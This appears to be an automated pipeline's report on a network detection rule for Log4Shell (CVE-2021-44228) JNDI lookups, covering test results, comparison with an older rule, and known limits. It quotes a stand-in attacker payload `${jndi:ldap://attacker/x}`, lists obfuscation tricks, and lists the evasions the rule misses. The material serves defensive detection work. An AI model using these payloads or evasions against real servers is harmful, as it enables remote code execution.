# Rule 230 — Log4Shell (CVE-2021-44228) JNDI lookup in cleartext TCP/HTTP: PARTIAL

Status line: PARTIAL — `rules/230.log4shell_jndi_http.xml`. Detects Log4j JNDI lookups (`${jndi:ldap|rmi|dns|...:`), plain, obfuscated or percent-encoded, in the URI, method, any header or body of cleartext HTTP; 19/19 crafted variants and 10/10 external attack pcaps (9 public + 1 repo) alert (1 alert each), 0 alerts on 10 crafted benign flows and 4 repo pcaps. PARTIAL because cyberlab was unavailable (Docker daemon not reachable), so no lab-capture trace exists; the generated traces are `crafted`.

## How the attack works and how the rule detects it
An attacker sends any HTTP request whose URI, headers (User-Agent, X-Api-Version, Referer, Cookie, Authorization) or body contains a Log4j lookup `${jndi:ldap://attacker/x}`; a vulnerable log4j-core (2.0-beta9..2.15.0) resolves it and loads remote code. Attackers hide it with nested lookups (`${::-j}`, `${lower:..}`, `${env:X:-j}`), percent-encoding and base64 Basic auth. The rule is a single-packet signature (THEN, delay 0): event 1 calls `em_find_log4shell(tcp.p_payload, tcp.payload_len)`, which (after a cheap `$`/`%24` prefilter) copies at most 8 KB, percent-decodes and lower-cases it, resolves innermost `${x:-y}`, `${lower:y}`, `${upper:y}` lookups, masks unknown lookups, and alerts on `${jndi:<ldap|ldaps|rmi|dns|iiop|corba|nis|http|https>:`; an `Authorization: Basic` value is base64-decoded and scanned the same way. Event 2 `(ip.src != ip.dst)` adds the addresses to the alert.

## How the attack works and how the rule detects it (added on 2026-11-27, after the run)

_Added for [#62](https://github.com/montimage-projects/security-rule-generator/issues/62), after the run: written from the rule files and this report, with sources limited to those already recorded in the repository. Each rule file gained a matching `Attack:` / `Signal:` / `Sources:` header comment; no rule logic changed._

### Rule 230 — Log4Shell (CVE-2021-44228) JNDI lookup in cleartext TCP/HTTP

**Attack.** The attacker sends a request in which a field the server logs (URI, HTTP method, User-Agent, X-Api-Version, Referer, Cookie, Authorization or the body) holds a Log4j lookup such as `${jndi:ldap://attacker/x}`. A vulnerable log4j-core (2.0-beta9 to 2.15.0) expands the lookup when it logs the string, connects to the attacker's LDAP or RMI server and loads and runs the class it returns. Attackers hide the word `jndi` with nested lookups that Log4j itself resolves (`${::-j}`, `${lower:J}`, `${env:X:-}`) and with percent-encoding, so a fixed string match misses them.

**Signal.** In the first 8192 bytes of a cleartext TCP segment on any port: `${jndi:` followed by a scheme and `:` (ldap, ldaps, rmi, dns, iiop, corba, nis, http, https), after one round of percent-decoding, lower-casing and resolving the obfuscating lookups; the same test runs on the base64-decoded value of an `Authorization: Basic` header. It is distinctive because ordinary traffic carries no JNDI lookup to a remote naming service, while `${env:HOME:-x}`, `${java:version}`, `${jndi}`, a bad scheme or `jndi:ldap://` without `${` do not match (10 crafted benign flows: 0 alerts). The rule does not check direction: the attack travels client to server, but a server response that echoes the lookup would match too.

**Rule logic.** A single-packet ATTACK property, `THEN` with delay 0 ms. Event 1 is `#em_find_log4shell(tcp.p_payload, tcp.payload_len) == 1`: if the segment holds `$` or `%24`, it copies up to 8192 bytes, decodes `%XX` once, lower-cases, then takes each first `}` with its opening `${`: `jndi:<scheme>:` alerts, `${x:-y}` (checked first), `${lower:y}` and `${upper:y}` become y, and any other lookup is masked as text so the lookups around it still resolve; a lookup left unclosed at the end is also checked. Then, for any segment, an `Authorization:` line with `Basic` (any case, flexible spaces) is base64-decoded and scanned the same way. Event 2 `(ip.src != ip.dst)` adds the addresses. The rule and the report agree; research.md lists ldap-http-method-ev0 as a stage-2-only negative control, but the report and rule comment treat it as the method-token attack and the rule alerts on it.

**Look-alikes.** Because it reads `tcp.p_payload`, the rule also fires on Log4Shell strings in any cleartext TCP protocol (LDAP, SMTP, syslog), and on security blogs or WAF logs sent in clear that quote `${jndi:ldap:` (report, not tested). Benign coverage is 4 repo pcaps plus the crafted benign flows; no large real-world benign corpus.

**Evasions.** Missed (report): a lookup split across two TCP segments or past 8192 bytes, TLS, double percent-encoding (`%2524`), and lookups built from other functions (`${sys:..}`, `${base64:..}`, `${date:..}`, `${env:X}` without a default). Unknown lookups inside the JNDI URL host are handled. All 19 crafted variants and 10 external attack pcaps alerted.

**Sources.**
- Attack: https://www.cve.org/CVERecord?id=CVE-2021-44228 — CVE record: attacker-controlled log text makes Log4j load code from LDAP and other JNDI endpoints.
- Attack: https://github.com/nhnghia/log4shell-pcaps — evasion table EV1–EV8 and public pcaps of each carrier field.
- Detection: https://rules.emergingthreats.net/open/ — ET Open public rule index; the run's research cites ET sid 2034647 "ET EXPLOIT Apache log4j RCE Attempt (http ldap) (CVE-2021-44228)" as an existing network signature (indicator only, not fetched).

**References.** Added on 2026-11-27 for #51, after the run: ids taken only from this bundle's files and `landing-page/data/attack-references.json`, without a web search.
- ATT&CK: T1190 https://attack.mitre.org/techniques/T1190/ — Exploit Public-Facing Application
- CVE: CVE-2021-44228 https://nvd.nist.gov/vuln/detail/CVE-2021-44228 — JNDI features of Apache Log4j 2 do not protect against attacker-controlled LDAP and other JNDI endpoints, so an attacker who controls a logged string can run code


## Checks
| Check | Command / evidence | Observed | Status |
|---|---|---|---|
| DPI declared | `dpi_lookup.py check http.p_data http.p_data_len ip.src ip.dst` (first design); final rule uses `tcp.p_payload tcp.payload_len ip.src ip.dst` (declared, shown by `rule_info` in test_rule `info` line) | 4/4 found | PASS |
| DPI extracted | `probe_attrs.sh ext/ldap-uri-params-ev2.pcap http.p_data ...`; `probe_attrs.sh ext/ldap-http-method-ev0.pcap tcp.p_payload` | counts > 0 (tcp.p_payload 84 pkts, shows `${...} /test HTTP/1.1`); http.header unsupported type, http.p_hdr count 0 (not used) | PASS |
| Compile (-Werror) + lint | `test_rule.sh --rule rules/230.log4shell_jndi_http.xml --id 230 --valgrind ...` | built, lint PASS | PASS |
| Runtime | same, with `--valgrind` (`--error-exitcode=99 --leak-check=no`) | exit 0 on all 16 pcaps | PASS |
| Detection | 1 crafted attack pcap (19 variants) + 10 external/repo attack pcaps | 19 alerts / 1 alert each on the 10 external attack pcaps, see below | PASS (crafted+external; lab capture UNTESTED) |
| False positives | crafted benign (10 flows), `http_1flow_p30`, `http_mal`, `19.SQLI`, `15.nikto` | 0 alerts each | PASS |
| Regression | `regression.sh` vs baseline | baseline 0/36 failing; after rule: 1 new failure (`77.log4shel_ldap_uri_params_ev0_1request`, ids = 230 only, true detection) registered; final 0 failing of 37 | PASS |
| `check/` registration | `add_check.sh --id 230 --pcap ... --name 230.log4shell_jndi_http`; again on the 77 pcap | `make _check.<name> => OK` both | PASS |
| Existing-rule search | Step 2 + re-check (`grep` jndi/log4 in rules/*.xml) | rule 77 compared; rule 222 related (DICOM Patient Name, `strstr "${jndi"`), not compared | — |
| External traces | `compare/new.txt` | 9 public attack traces + repo 77 pcap: no misses after iteration 2 | NOTE iteration 1 miss fixed (see Limits) |
| cyberlab lab traces | `cyberlab doctor` | `Error: the Docker daemon is not reachable` | UNTESTED |

Iterations: 2/5 (run 1 on `http.p_data` missed `ldap-http-method-ev0.pcap`: a lookup in the HTTP method token is never dissected as HTTP; run 2 on `tcp.p_payload` fixed it, no regression).

## Results per trace
| Trace | Kind | Provenance | Role | Expected | New rule 230 | Existing rule 77 |
|---|---|---|---|---|---|---|
| `check/pcap/230.log4shell_jndi_http.pcap` (19 flows, sha256 ccb2661f3e5c) | generated | crafted (`check/lab/230.log4shell_jndi_http/gen.py`) | attack: plain/UA/XFF/X-Api-Version/Referer/Cookie/POST body/percent-encoded/upper-case/env/lower-upper/`::-`/nested/many-colons/unknown-lookup-in-host/unterminated/Basic b64 x2 | ≥19 | 19 | 4 |
| `check/lab/230.log4shell_jndi_http/benign.pcap` (10 flows, sha256 aeba2ace301e) | generated | crafted (same gen.py) | benign (template text, `${env:HOME:-x}`, `jndi:ldap://` without `${`, `$5`, `${jndi}`, `${java:version}`, bad scheme, plain Basic, JSON body) | 0 | 0 | 0 |
| `check/pcap/77.log4shel_ldap_uri_params_ev0_1request.pcap` (a8e400806a33) | external | repo | attack (URI, `${::-j}` encoded) | ≥1 | 1 | 1 |
| ldap-uri-params-ev0.pcap (f328c22f25fa) | external | public https://github.com/nhnghia/log4shell-pcaps/raw/main/log4shell-ldap-pcaps/ | attack URI | ≥1 | 1 | 1 |
| ldap-uri-params-ev2.pcap (9c7399831393) | external | public, same repo | attack URI `${lower:jndi}` | ≥1 | 1 | 1 |
| ldap-uri-params-ev6.pcap (6c2d6326c55f) | external | public, same repo | attack URI `${env:DOESNOTEXIST:-}` | ≥1 | 1 | 0 |
| ldap-user-agent-ev0.pcap (fc7c10462361) | external | public, same repo | attack User-Agent | ≥1 | 1 | 1 |
| ldap-user-agent-ev5.pcap (d6b04d1e2e9d) | external | public, same repo | attack User-Agent upper/lower | ≥1 | 1 | 1 |
| ldap-basic-auth-ev7.pcap (8eedebe9bc86) | external | public, same repo | attack Authorization Basic (base64) | ≥1 | 1 | 0 |
| rmi-uri-params-ev0.pcap (3614dcfad4cd) | external | public, rmi-pcaps dir | attack URI, rmi | ≥1 | 1 | 1 |
| rmi-x-api-version-ev0.pcap (9e877e9f6d44) | external | public, rmi-pcaps dir | attack X-Api-Version header | ≥1 | 1 | 0 |
| ldap-http-method-ev0.pcap (655a3e01268b) | external | public, ldap-pcaps dir | attack, lookup in HTTP method token | ≥1 | 1 | 0 |
| `check/pcap/http_1flow_p30.pcap`, `http_mal.pcap`, `19.SQLI.pcap`, `15.nikto.pcap` | external | repo | benign HTTP / other web attacks | 0 | 0 each | 0 each |

Full SHA-256 values are in `research.md`. Provenance of downloaded traces: public (URL + SHA-256), never executed.

## Comparison with existing rules
- `rules/77.log4shell_attack.xml` (found in Step 2; match basis: CVE keyword + same indicator). It runs `em_check_log4shell` on `http.uri` OR `http.user_agent` against a fixed list of 16 exact signatures after URL-decoding, lower-casing and space removal. Because an event is evaluated only when every attribute it names is present, it needs both attributes on the packet. It has no plain `${jndi:ldap://` signature and misses headers other than UA. Its upper-case `DOESNOTEXIST` signature never matches the lower-cased buffer (misses ev6). On the 10 external attack traces: rule 77 detects 6, misses ev6 (env default), basic-auth ev7, x-api-version and http-method (4 misses); rule 230 detects all 10. On crafted: 4/19 vs 19/19. Benign: both 0. Verdict: **new rule adds coverage** (rule 77 is a subset of the detections of 230 on every trace here). Rule 77 findings (not changed by this run): signature case bug, URI+UA only.
- `rules/222.detect_patient_data_injection.xml`: checks `${jndi` in the DICOM Patient Name only — related, not compared (different protocol/field).
- `rules/33`, `15`, `34`: share `http.uri`/`http.user_agent` but other signatures — related, not compared.
- Other engines: no rule text was fetched or compared this run (Step 2 cited ET Open only as an index; nothing copied).

## Artifacts
- Rule: `rules/230.log4shell_jndi_http.xml`
- Test: `check/pcap/230.log4shell_jndi_http.pcap`, `check/expect/230.log4shell_jndi_http.csv`; also `check/expect/77.log4shel_ldap_uri_params_ev0_1request.csv` (now holds rule 230's alert on that pcap)
- Comparison runs: `$WORK/compare/new.txt`, `$WORK/compare/existing-77.txt`
- Lab: `check/lab/230.log4shell_jndi_http/` (`gen.py`, `benign.pcap`); no cyberlab mission (Docker unavailable)
- DPI request: none needed. Issue: not filed (Issue: no). PR: not opened (PR: no; unattended).

## Sources
- https://www.cve.org/CVERecord?id=CVE-2021-44228 (fetch_intel.py output in `intel.txt`); https://logging.apache.org/log4j/2.x/security.html
- https://github.com/nhnghia/log4shell-pcaps (evasion table EV1–EV8, external pcaps)
- Pcaps: see Results per trace; crafted ones come from `gen.py` (Scapy 2.5.0), never lab captures.

## Limits and assumptions
- cyberlab unavailable (`Docker daemon not reachable`): no lab capture. Crafted traces prove field/payload detection only; real server timing, TCP segmentation and framing are UNTESTED (the rule has no window/rate/order logic, but segmentation is untested).
- Rule works per TCP segment (max 8192 bytes, up to the segment's payload length): a lookup split across two TCP segments, TLS-wrapped traffic, double percent-encoding (`%2524`), and lookups built from other functions (`${sys:..}`, `${base64:..}`, `${date:..}`, `${env:X}` without default) are not detected. Unknown lookups inside the JNDI URL (host part) are handled.
- Using `tcp.p_payload` (not an HTTP attribute) also alerts on Log4Shell strings in any cleartext TCP protocol (e.g. LDAP/SMTP/syslog): intended, but a broader scope than the "HTTP" in the rule file name. Cost: every TCP segment gets a cheap `$`/`%24` scan (≤8 KB); performance was not benchmarked (UNTESTED).
- Possible false positives: security blogs/WAF logs transmitted in clear that quote `${jndi:ldap:`. Benign coverage is limited to 4 repo pcaps + crafted benign; no large real-world benign corpus (UNTESTED).
- Intent, thresholds and design were accepted via recommended answers (unattended): ASSUMED.
- Iteration 1 miss (HTTP method token) was fixed in iteration 2, not just explained.
- Valgrind ran with `--leak-check=no`.
- The expect file's timestamp column changes per run; harness compares columns 5+.
- `examples/README.md` Runs table: not present in the bundle destination, so no row added.

## Decision
No approval needed to keep the files local. Before merging: (1) re-run with Docker available to replace the crafted traces with a cyberlab capture (status would then be eligible for COMPLETE); (2) rule 230 detects everything rule 77 detects on all traces here, so the maintainer may prefer to keep both (77 untouched) or retire 77 — a decision for the maintainer; (3) rule 77's case bug (DOESNOTEXIST) could be filed separately.
